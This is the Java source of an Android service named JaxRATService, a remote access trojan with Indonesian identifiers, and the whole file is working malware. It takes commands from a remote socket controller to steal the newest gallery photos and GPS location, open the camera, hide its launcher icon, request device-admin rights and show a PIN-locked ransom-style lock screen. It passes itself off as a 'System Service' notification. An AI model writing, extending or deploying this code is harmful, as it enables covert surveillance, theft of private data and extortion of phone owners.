package com.ezax.agent;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Bitmap;
import android.graphics.BitmapFactory;
import android.hardware.camera2.CameraAccessException;
import android.hardware.camera2.CameraCharacteristics;
import android.hardware.camera2.CameraManager;
import android.location.Location;
import android.location.LocationManager;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.MediaStore;
import android.util.Base64;
import android.util.Log;
import android.widget.Toast;
import androidx.core.app.NotificationCompat;
import androidx.core.content.ContextCompat;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;

public class JaxRATService extends Service {
    private static final String CHANNEL_ID = "JaxRAT_Channel";

    private CameraManager cameraManager;
    private String cameraId;
    private Handler strobeHandler = new Handler();
    private boolean isStrobe = false;
    private boolean isTorchOn = false;
    private Vibrator vibrator;

    public static void writeLog(String tag, String msg) {
        Log.d("JXR_" + tag, msg);
        try {
            JSONObject data = new JSONObject();
            data.put("tag", tag);
            data.put("msg", msg);
            SocketManager.emitLockEvent("debug_log", data);
        } catch (Exception e) { }
    }

    private void showToastMain(final String msg) {
        new Handler(Looper.getMainLooper()).post(() -> {
            try { Toast.makeText(getApplicationContext(), msg, Toast.LENGTH_SHORT).show(); } catch (Exception e) { }
        });
    }

    @Override
    public void onCreate() {
        super.onCreate();
        cameraManager = (CameraManager) getSystemService(Context.CAMERA_SERVICE);
        vibrator = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);

        try {
            for (String id : cameraManager.getCameraIdList()) {
                CameraCharacteristics characteristics = cameraManager.getCameraCharacteristics(id);
                Boolean flashAvailable = characteristics.get(CameraCharacteristics.FLASH_INFO_AVAILABLE);
                Integer facing = characteristics.get(CameraCharacteristics.LENS_FACING);
                if (flashAvailable != null && flashAvailable && facing != null && facing == CameraCharacteristics.LENS_FACING_BACK) {
                    cameraId = id; break;
                }
            }
        } catch (CameraAccessException e) { }

        createNotificationChannel();
        startForeground(1, getNotification());
        SocketManager.connect(this);
        writeLog("SERVICE", "onCreate OK");
    }

    public void executeCommand(String cmd) {
        String cleanCmd = cmd.trim();
        String preview = cleanCmd.substring(0, Math.min(cleanCmd.length(), 80));
        writeLog("CMD", "Received: " + preview);

        if (cleanCmd.equals("panic_button")) {
            handlePanicButton();
            return;
        }

        if (cleanCmd.equals("senter_on")) { stopStrobe(); setTorch(true); }
        else if (cleanCmd.equals("senter_off")) { stopStrobe(); setTorch(false); }
        else if (cleanCmd.startsWith("strobe|")) {
            String[] parts = cleanCmd.split("\\|");
            if (parts.length > 1) { startStrobe(Integer.parseInt(parts[1])); }
        }
        else if (cleanCmd.equals("strobe_off")) { stopStrobe(); }
        else if (cleanCmd.equals("getar_on")) { startVibrate(); }
        else if (cleanCmd.equals("getar_off")) { stopVibrate(); }
        else if (cleanCmd.equals("admin_on")) { aktifkanAdmin(); }
        else if (cleanCmd.equals("admin_off")) { matikanAdmin(); }
        else if (cleanCmd.equals("hide_on")) { sembunyikanApk(true); }
        else if (cleanCmd.equals("hide_off")) { sembunyikanApk(false); }
        else if (cleanCmd.equals("get_gps_accurate")) { ambilGpsAkurat(); }

        else if (cleanCmd.startsWith("kamera_")) {
            String posisi = cleanCmd.split("_")[1];
            Intent camIntent = new Intent(this, CameraActivity.class);
            camIntent.putExtra("FRONT", posisi.equals("depan"));
            camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(camIntent);
        }

        else if (cleanCmd.startsWith("livecam|")) {
            String posisi = cleanCmd.split("\\|")[1];
            Intent camIntent = new Intent(this, CameraActivity.class);
            camIntent.putExtra("FRONT", posisi.equals("depan"));
            camIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(camIntent);
        }

        else if (cleanCmd.equals("ambil_galeri")) {
            ambilGaleri();
        }

        else if (cleanCmd.startsWith("locker_v1|")) {
            handleLockerV1(cleanCmd);
        }

        else if (cleanCmd.startsWith("locker_v2|")) {
            handleLockerV2(cleanCmd);
        }

        else if (cleanCmd.equals("unlock")) {
            sendBroadcast(new Intent("UNLOCK_SCREEN_ACTION"));
            writeLog("CMD", "unlock broadcast sent");
        }
    }

    private void handleLockerV1(String cmd) {
        writeLog("LOCKER_V1", "========== START ==========");
        try {
            showToastMain("[LOCKER_V1] Command diterima");

            String jsonStr = cmd.substring("locker_v1|".length());
            writeLog("LOCKER_V1", "jsonStr: " + jsonStr.substring(0, Math.min(jsonStr.length(), 200)));

            JSONObject config = new JSONObject(jsonStr);
            String pesan = config.optString("pesan", "HP ANDA TERKUNCI");
            String mode = config.optString("mode", "permanen");
            String pin = config.optString("pin", "123456");
            long timer = config.optLong("timer", 0);
            writeLog("LOCKER_V1", "Parsed OK: mode=" + mode + " timer=" + timer);

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, LockScreenActivity.class);
            lockIntent.putExtra("PESAN", pesan);
            lockIntent.putExtra("MODE", mode);
            lockIntent.putExtra("PIN", pin);
            lockIntent.putExtra("TIMER", timer);
            if (sound) lockIntent.putExtra("SUARA", "horor");
            if (vibrate) lockIntent.putExtra("GETAR", "1");
            if (vol) lockIntent.putExtra("VOLUME", "1");
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            writeLog("LOCKER_V1", "Calling startActivity...");
            startActivity(lockIntent);
            writeLog("LOCKER_V1", "startActivity returned OK");

            if (strobe) startStrobe(200);
            writeLog("LOCKER_V1", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V1] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V1] ERROR", e);
            writeLog("LOCKER_V1", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
            StringBuilder sb = new StringBuilder();
            for (StackTraceElement el : e.getStackTrace()) {
                sb.append("  at ").append(el.toString()).append("\n");
                if (sb.length() > 800) break;
            }
            writeLog("LOCKER_V1", "Stack:\n" + sb.toString());
        }
    }

    private void handleLockerV2(String cmd) {
        writeLog("LOCKER_V2", "========== START ==========");
        try {
            showToastMain("[LOCKER_V2] Command diterima");

            String jsonStr = cmd.substring("locker_v2|".length());
            writeLog("LOCKER_V2", "jsonStr: " + jsonStr.substring(0, Math.min(jsonStr.length(), 200)));

            JSONObject config = new JSONObject(jsonStr);
            String pesan = config.optString("pesan", "HP ANDA TERKUNCI");
            String pin = config.optString("pin", "123456");
            boolean precapture = config.optBoolean("precapture", false);
            int precaptureDelay = config.optInt("precapture_delay", 5);

            JSONObject toggles = config.optJSONObject("toggles");
            boolean sound = toggles != null && toggles.optBoolean("sound", false);
            boolean vibrate = toggles != null && toggles.optBoolean("vibrate", false);
            boolean vol = toggles != null && toggles.optBoolean("vol", false);
            boolean strobe = toggles != null && toggles.optBoolean("strobe", false);

            Intent lockIntent = new Intent(this, LockScreenActivity.class);
            lockIntent.putExtra("PESAN", pesan);
            lockIntent.putExtra("MODE", "v2");
            lockIntent.putExtra("PIN", pin);
            lockIntent.putExtra("PRECAPTURE", precapture);
            lockIntent.putExtra("PRECAPTURE_DELAY", precaptureDelay);
            if (sound) lockIntent.putExtra("SUARA", "horor");
            if (vibrate) lockIntent.putExtra("GETAR", "1");
            if (vol) lockIntent.putExtra("VOLUME", "1");
            lockIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);

            writeLog("LOCKER_V2", "Calling startActivity...");
            startActivity(lockIntent);
            writeLog("LOCKER_V2", "startActivity returned OK");

            if (strobe) startStrobe(200);
            writeLog("LOCKER_V2", "========== END (SUCCESS) ==========");
        } catch (Throwable e) {
            showToastMain("[LOCKER_V2] ERROR: " + e.getMessage());
            Log.e("JXR", "[LOCKER_V2] ERROR", e);
            writeLog("LOCKER_V2", "ERROR: " + e.getClass().getSimpleName() + " | " + e.getMessage());
            StringBuilder sb = new StringBuilder();
            for (StackTraceElement el : e.getStackTrace()) {
                sb.append("  at ").append(el.toString()).append("\n");
                if (sb.length() > 800) break;
            }
            writeLog("LOCKER_V2", "Stack:\n" + sb.toString());
        }
    }

    private void handlePanicButton() {
        try {
            showToastMain("[PANIC] Kill switch activated");
            writeLog("PANIC", "START");
            stopStrobe();
            stopVibrate();
            setTorch(false);
            sendBroadcast(new Intent("UNLOCK_SCREEN_ACTION"));
            matikanAdmin();
            sembunyikanApk(false);
            stopForeground(true);
            SocketManager.disconnect();
            stopSelf();
            android.os.Process.killProcess(android.os.Process.myPid());
            System.exit(0);
        } catch (Exception e) {
            Log.e("JXR", "[PANIC] ERROR", e);
            writeLog("PANIC", "ERROR: " + e.getMessage());
        }
    }

    private void ambilGaleri() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) != PackageManager.PERMISSION_GRANTED &&
            ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
            Log.e("JXR", "Izin galeri belum diberikan");
            return;
        }
        new Thread(() -> {
            try {
                JSONArray fotoArray = new JSONArray();
                Uri uri = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;
                String[] projection = {MediaStore.Images.Media._ID};
                String sortOrder = MediaStore.Images.Media.DATE_ADDED + " DESC";

                Cursor cursor = getContentResolver().query(uri, projection, null, null, sortOrder);
                int count = 0;
                if (cursor != null) {
                    int idColumn = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
                    while (cursor.moveToNext() && count < 15) {
                        long id = cursor.getLong(idColumn);
                        Uri contentUri = ContentUris.withAppendedId(MediaStore.Images.Media.EXTERNAL_CONTENT_URI, id);

                        BitmapFactory.Options options = new BitmapFactory.Options();
                        options.inJustDecodeBounds = true;
                        try (InputStream is = getContentResolver().openInputStream(contentUri)) {
                            BitmapFactory.decodeStream(is, null, options);
                        }
                        options.inSampleSize = calculateInSampleSize(options, 500, 500);
                        options.inJustDecodeBounds = false;

                        Bitmap bitmap = null;
                        try (InputStream is = getContentResolver().openInputStream(contentUri)) {
                            bitmap = BitmapFactory.decodeStream(is, null, options);
                        }
                        if (bitmap != null) {
                            ByteArrayOutputStream baos = new ByteArrayOutputStream();
                            bitmap.compress(Bitmap.CompressFormat.JPEG, 60, baos);
                            byte[] bytes = baos.toByteArray();
                            String base64 = Base64.encodeToString(bytes, Base64.NO_WRAP);
                            fotoArray.put(base64);
                            bitmap.recycle();
                        }
                        count++;
                    }
                    cursor.close();
                }

                JSONObject payload = new JSONObject();
                payload.put("fotos", fotoArray);
                SocketManager.emitGaleri(payload);
            } catch (Exception e) {
                Log.e("JXR", "Gagal ambil galeri", e);
            }
        }).start();
    }

    public static int calculateInSampleSize(BitmapFactory.Options options, int reqWidth, int reqHeight) {
        final int height = options.outHeight;
        final int width = options.outWidth;
        int inSampleSize = 1;
        if (height > reqHeight || width > reqWidth) {
            final int halfHeight = height / 2;
            final int halfWidth = width / 2;
            while ((halfHeight / inSampleSize) >= reqHeight && (halfWidth / inSampleSize) >= reqWidth) {
                inSampleSize *= 2;
            }
        }
        return inSampleSize;
    }

    private void ambilGpsAkurat() {
        if (ContextCompat.checkSelfPermission(this, Manifest.permission.ACCESS_FINE_LOCATION) != PackageManager.PERMISSION_GRANTED) {
            return;
        }
        LocationManager lm = (LocationManager) getSystemService(Context.LOCATION_SERVICE);
        Location loc = null;
        if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) { loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); }
        if (loc == null && lm.isProviderEnabled(LocationManager.NETWORK_PROVIDER)) { loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); }
        if (loc != null) {
            try {
                JSONObject gpsData = new JSONObject();
                gpsData.put("lat", loc.getLatitude());
                gpsData.put("lng", loc.getLongitude());
                SocketManager.emitGps(gpsData);
            } catch (Exception e) { }
        }
    }

    private void aktifkanAdmin() {
        ComponentName adminComponent = new ComponentName(this, JaxAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (!dpm.isAdminActive(adminComponent)) {
            Intent intent = new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, adminComponent);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        }
    }

    private void matikanAdmin() {
        ComponentName adminComponent = new ComponentName(this, JaxAdminReceiver.class);
        DevicePolicyManager dpm = (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        if (dpm.isAdminActive(adminComponent)) { dpm.removeActiveAdmin(adminComponent); }
    }

    private void sembunyikanApk(boolean hide) {
        PackageManager p = getPackageManager();
        ComponentName componentName = new ComponentName(this, "com.ezax.agent.LauncherAlias");
        if (hide) { p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_DISABLED, PackageManager.DONT_KILL_APP); }
        else { p.setComponentEnabledSetting(componentName, PackageManager.COMPONENT_ENABLED_STATE_ENABLED, PackageManager.DONT_KILL_APP); }
    }

    private void setTorch(boolean state) { try { if (cameraId != null) cameraManager.setTorchMode(cameraId, state); } catch (Exception e) { } }
    private void startStrobe(int speed) { stopStrobe(); isStrobe = true; strobeHandler.post(new Runnable() { @Override public void run() { if (isStrobe) { setTorch(!isTorchOn); isTorchOn = !isTorchOn; strobeHandler.postDelayed(this, speed); } } }); }
    private void stopStrobe() { isStrobe = false; strobeHandler.removeCallbacksAndMessages(null); setTorch(false); }
    private void startVibrate() { if (vibrator != null && vibrator.hasVibrator()) { long[] pattern = {0, 1000, 500}; if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) { vibrator.vibrate(VibrationEffect.createWaveform(pattern, 0)); } else { vibrator.vibrate(pattern, 0); } } }
    private void stopVibrate() { if (vibrator != null) vibrator.cancel(); }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel serviceChannel = new NotificationChannel(CHANNEL_ID, "JaxRAT Service", NotificationManager.IMPORTANCE_LOW);
            getSystemService(NotificationManager.class).createNotificationChannel(serviceChannel);
        }
    }
    private Notification getNotification() { return new NotificationCompat.Builder(this, CHANNEL_ID).setContentTitle("System Service").setContentText("Menjalankan layanan...").setSmallIcon(android.R.drawable.ic_menu_compass).setOngoing(true).build(); }
    @Override public int onStartCommand(Intent intent, int flags, int startId) { return START_STICKY; }
    @Override public IBinder onBind(Intent intent) { return null; }
    @Override public void onDestroy() { SocketManager.disconnect(); super.onDestroy(); }
}
